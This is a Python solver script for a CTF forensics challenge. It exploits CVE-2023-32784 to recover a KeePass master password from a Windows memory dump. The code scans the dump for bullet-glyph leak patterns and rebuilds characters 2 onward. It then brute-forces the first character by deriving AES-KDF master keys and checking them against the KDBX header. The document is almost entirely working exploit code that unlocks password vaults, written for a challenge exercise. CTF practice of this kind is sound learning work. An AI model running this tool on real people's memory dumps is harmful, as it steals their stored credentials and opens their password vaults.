#!/usr/bin/env python3
"""
moon_memdump1 — LMC Advanced CTF (Mekong Lance) — Forensics

Recovers "her secret" = the password that unlocks the KeePass database named
"Secret", i.e. the KDBX *master password*, straight out of a Windows memory dump.

The dump runs KeePass 2.51.1 (vulnerable to CVE-2023-32784) with the database
C:\\Users\\Sivgech\\Documents\\work\\Hc3gSiv2.kdbx open.  KeePass builds the master
password in a dialog that leaks every character except the first as a run of
bullet glyphs (U+25CF / U+2022).  The number of bullets before a leaked
character gives its position:

    N bullets  ->  password position N+1   (position 1 is never leaked)

We recover positions 2..N from the dump, then brute-force the single missing
first character against the real KDBX header (derive the AES-KDF master key for
each candidate and check it against the header's StreamStartBytes).  The match
is the master password.

Run it directly against the raw memory image (pure Python + pycryptodome):

    python3 solve.py ./moon_memdump1.raw
"""

import argparse
import bisect
import hashlib
import mmap
import re
import string
import struct
from collections import Counter

from Crypto.Cipher import AES

KDBX_SIG = bytes.fromhex("03d9a29a67fb4bb5")   # Signature1=0x9AA2D903 Signature2=0xB54BFB67
# bullet glyphs, stored UTF-16LE: U+2022 = 22 20, U+25CF = cf 25
BULLET_RE = re.compile(rb"(?:(?:\x22\x20)|(?:\xcf\x25)){1,64}([\x20-\x7e])\x00")


def parse_header(buf, off):
    """Parse a KDBX 3.1 header beginning at `off`. Returns (fields, header_end)."""
    if buf[off:off + 8] != KDBX_SIG:
        return None
    ver = struct.unpack("<I", buf[off + 8:off + 12])[0]
    if ver != 0x00030001:
        return None
    p = off + 12
    fields = {}
    while p < off + 4096:
        fid = buf[p]
        flen = struct.unpack("<H", buf[p + 1:p + 3])[0]
        fields[fid] = buf[p + 3:p + 3 + flen]
        p += 3 + flen
        if fid == 0:
            break
    if not {4, 5, 6, 7, 8, 9, 10}.issubset(fields):
        return None
    return fields, p


def recover_partial_password(buf):
    """
    CVE-2023-32784: pull the bullet-glyph leak out of the dump and reconstruct
    password positions 2..N (position 1 is unrecoverable).

    Position 2 (one bullet before the char) is very noisy in a full physical
    dump, so we anchor on the cleanly-clustered positions 3..N and keep only the
    position-2 candidates that sit inside those same leak clusters.
    """
    matches = {}  # bullet_count -> list[(offset, char)]
    for m in BULLET_RE.finditer(buf):
        run = m.group(0)[:-2]                       # drop the leaked char + NUL
        nb = run.count(b"\x22\x20") + run.count(b"\xcf\x25")
        if nb < 1:
            continue
        matches.setdefault(nb, []).append((m.start(), chr(m.group(1)[0])))
    if not matches:
        raise SystemExit("[!] no bullet-glyph leak found in dump")

    max_n = max(matches)

    # anchors = offsets of the reliably-clustered positions (bullet count >= 2)
    anchors = []
    for n in range(2, max_n + 1):
        best = Counter(ch for _, ch in matches.get(n, [])).most_common(1)
        if best:
            anchors.extend(off for off, ch in matches[n] if ch == best[0][0])
    anchors.sort()

    def near_anchor(off, win=250000):
        i = bisect.bisect_left(anchors, off - win)
        return i < len(anchors) and anchors[i] <= off + win

    partial = []
    for n in range(1, max_n + 1):
        pool = matches.get(n, [])
        if n == 1:
            pool = [(off, ch) for off, ch in pool if near_anchor(off)]
        best = Counter(ch for _, ch in pool).most_common(1)
        if not best:
            raise SystemExit(f"[!] no leak candidate for position {n + 1}")
        partial.append(best[0][0])
    return "".join(partial)


def derive_master_key(password, master_seed, transform_seed, rounds):
    """KeePass AES-KDF: composite key -> AES-256-ECB^rounds -> SHA256 -> master."""
    # composite key = SHA256( SHA256(password) || keyfile_composite )  (no keyfile)
    pw_hash = hashlib.sha256(password.encode("utf-8")).digest()
    composite = hashlib.sha256(pw_hash).digest()
    ecb = AES.new(transform_seed, AES.MODE_ECB)
    key = composite
    for _ in range(rounds):
        key = ecb.encrypt(key)
    transformed = hashlib.sha256(key).digest()
    return hashlib.sha256(master_seed + transformed).digest()


def main():
    ap = argparse.ArgumentParser(description="moon_memdump1 solver")
    ap.add_argument("dump", help="path to the raw memory image")
    args = ap.parse_args()

    with open(args.dump, "rb") as f:
        buf = mmap.mmap(f.fileno(), 0, access=mmap.ACCESS_READ)

    # 1. locate the KDBX header and its crypto parameters
    off = buf.find(KDBX_SIG)
    if off < 0:
        raise SystemExit("[!] KDBX header not found in dump")
    fields, hend = parse_header(buf, off)
    master_seed = fields[4]
    transform_seed = fields[5]
    rounds = struct.unpack("<Q", fields[6])[0]
    iv = fields[7]
    stream_start = fields[9]                       # expected plaintext prefix
    ct_first = buf[hend:hend + len(stream_start)]  # first block(s) of ciphertext

    # 2. recover the leaked password tail (positions 2..N) via CVE-2023-32784
    partial = recover_partial_password(buf)
    print(f"[*] CVE-2023-32784 leak (positions 2..{len(partial)+1}): {partial!r}")

    # 3. brute-force the single missing first character against the real header
    found = None
    for c in string.printable[:95]:                # printable ASCII
        cand = c + partial
        mkey = derive_master_key(cand, master_seed, transform_seed, rounds)
        if AES.new(mkey, AES.MODE_CBC, iv).decrypt(ct_first) == stream_start:
            found = cand
            break
    if not found:
        # fall back: maybe the whole password is directly leaked somewhere
        raise SystemExit("[!] first-character brute force failed")

    print(f"[*] master password recovered: {found!r}")
    print(f"\n[+] FLAG: LMC{{{found}}}")


if __name__ == "__main__":
    main()
